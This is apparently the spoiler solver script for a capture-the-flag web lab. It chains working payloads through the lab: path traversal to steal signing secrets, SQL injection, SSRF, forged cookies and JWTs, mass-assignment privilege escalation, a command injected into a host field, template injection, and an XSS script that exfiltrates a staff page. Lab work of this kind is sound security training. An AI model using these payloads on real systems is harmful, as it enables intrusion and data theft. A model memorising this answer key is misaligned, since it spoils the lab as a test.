"""SPOILERS. Solves Northwind end to end and prints all twelve flags.

    python solve.py http://127.0.0.1:<port>

Only HTTP, the way a student would. It does not read the source or the environment. The JWT and the
"remember me" cookie are signed here by hand (solver-base has no jwt library), with the two secrets read
out of config.ini through the path-traversal flaw.
"""
import hashlib
import hmac
import json
import re
import sys
import time
from base64 import urlsafe_b64encode

import requests

BASE = sys.argv[1].rstrip("/")
FLAG = re.compile(r"pwnlabs\{[^}]+\}")
found = {}


def show(key, text):
    if text and (m := FLAG.search(text)):
        found[key] = m.group(0)
        print(f"{key:11} {m.group(0)}")
        return m.group(0)
    print(f"{key:11} NOT FOUND")
    return None


def b64(data: bytes) -> str:
    return urlsafe_b64encode(data).rstrip(b"=").decode()


def jwt_hs256(payload: dict, secret: str) -> str:
    head = b64(json.dumps({"alg": "HS256", "typ": "JWT"}, separators=(",", ":")).encode())
    body = b64(json.dumps(payload, separators=(",", ":")).encode())
    signing = f"{head}.{body}".encode()
    sig = b64(hmac.new(secret.encode(), signing, hashlib.sha256).digest())
    return f"{head}.{body}.{sig}"


# 1. recon: robots.txt points at the old /legacy/ folder.
robots = requests.get(f"{BASE}/robots.txt", timeout=10).text
assert "/legacy/" in robots
show("recon", requests.get(f"{BASE}/legacy/CHANGELOG.txt", timeout=10).text)

# 2. traversal: climb out of the downloads folder into config.ini (and keep the two secrets it holds).
config = requests.get(f"{BASE}/download", params={"file": "../config.ini"}, timeout=10).text
show("traversal", config)
jwt_secret = re.search(r"jwt_secret\s*=\s*(\S+)", config)[1]
cookie_secret = re.search(r"cookie_secret\s*=\s*(\S+)", config)[1]

# 3. sqli: the product search reaches the staff-only vault table.
inject = "' UNION SELECT 'x', secret, 0 FROM vault-- "
show("sqli", requests.get(f"{BASE}/search", params={"q": inject}, timeout=10).text)

# 4. ssrf: the preview tool fetches the server's own internal service.
ssrf = requests.get(f"{BASE}/preview", params={"url": f"{BASE.split('//')[0]}//127.0.0.1:8090/internal/pricing"}, timeout=10)
show("ssrf", ssrf.text)

# A trade account for the customer-level flags.
me = requests.Session()
name = "solver" + str(int(time.time()))
me.post(f"{BASE}/register", data={"username": name, "password": "test1234"}, timeout=10)

# 5. idor: read an order that belongs to another customer.
for order_id in range(1, 6):
    page = me.get(f"{BASE}/orders/{order_id}", timeout=10).text
    if FLAG.search(page):
        show("idor", page)
        break

# 6. logic: a negative line pays for the Reserve bottle.
me.post(f"{BASE}/cart/add", data={"slug": "reserve", "qty": "1"}, timeout=10)
me.post(f"{BASE}/cart/add", data={"slug": "olives", "qty": "-47"}, timeout=10)
done = me.post(f"{BASE}/checkout", data={}, timeout=10)
show("logic", done.text)

# 7. cookie: forge the "remember me" cookie with vip set, signed with the leaked default secret.
body = urlsafe_b64encode(json.dumps({"user": name, "vip": True}).encode()).decode()
mac = hmac.new(cookie_secret.encode(), body.encode(), hashlib.sha256).hexdigest()
vip = requests.get(f"{BASE}/vip", cookies={"remember": f"{body}.{mac}"}, timeout=10)
show("cookie", vip.text)

# 8. massassign: the profile form writes the account's role; become staff.
me.post(f"{BASE}/account", data={"name": name, "email": "x@x.test", "role": "staff"}, timeout=10)
show("massassign", me.get(f"{BASE}/staff", timeout=10).text)

# 9. jwt: forge an admin session token with the leaked signing key.
admin = jwt_hs256({"sub": "0", "name": "x", "role": "admin", "bot": False}, jwt_secret)
show("jwt", requests.get(f"{BASE}/admin", cookies={"sid": admin}, timeout=10).text)

# 10. cmdi: inject a command into the staff diagnostics tool (we are staff now).
cmd = me.post(f"{BASE}/staff/tools", data={"host": "x; cat notes.txt"}, timeout=15).text
show("cmdi", cmd)

# 11. ssti: the report title is rendered as a template, so it can read the app config.
ssti = me.get(f"{BASE}/staff/report", params={"title": "{{config['WAREHOUSE_REPORT_KEY']}}"}, timeout=10).text
show("ssti", ssti)

# 12. xss: a message runs in the staff clerk's browser, steals the pager key and leaves it on the beacon.
script = ("<script>fetch('/staff/pager').then(r=>r.text())"
          ".then(t=>fetch('/beacon?d='+encodeURIComponent(t)))</script>")
for attempt in range(8):
    requests.post(f"{BASE}/contact", data={"name": "buyer", "message": script}, timeout=10)
    for _ in range(6):
        time.sleep(2)
        beacon = requests.get(f"{BASE}/beacon", timeout=10).text
        if FLAG.search(beacon):
            break
    if FLAG.search(beacon):
        break
show("xss", beacon)

print(f"\n{len(found)} of 12 flags")
sys.exit(0 if len(found) == 12 else 1)
